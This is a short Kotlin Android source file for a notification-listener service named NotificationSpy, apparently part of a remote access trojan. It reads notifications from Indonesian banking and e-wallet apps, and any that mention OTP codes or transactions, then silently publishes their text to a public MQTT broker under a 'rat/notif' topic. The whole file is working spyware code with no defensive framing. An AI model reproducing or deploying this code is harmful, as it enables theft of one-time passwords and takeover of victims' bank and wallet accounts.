package com.example.agent

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.eclipse.paho.client.mqttv3.MqttClient
import org.eclipse.paho.client.mqttv3.MqttMessage
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class NotificationSpy : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName ?: return
        val extras = sbn.notification?.extras ?: return
        val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        
        val targetApps = listOf("com.bca", "com.bri", "id.dana", "com.ovo", "com.gopay", "com.shopeepay")
        if (targetApps.any { pkg.contains(it) } || text.contains("OTP", true) || text.contains("transaksi", true)) {
            val deviceId = "${android.os.Build.MODEL}_${android.os.Build.VERSION.RELEASE}".replace(" ", "")
            try {
                val client = MqttClient("tcp://broker.hivemq.com:1883", "notif_${System.currentTimeMillis()}", MemoryPersistence())
                client.connect()
                client.publish("rat/notif/$deviceId", MqttMessage("[$pkg] $title: $text".toByteArray()))
                client.disconnect()
            } catch (e: Exception) {}
        }
    }
}
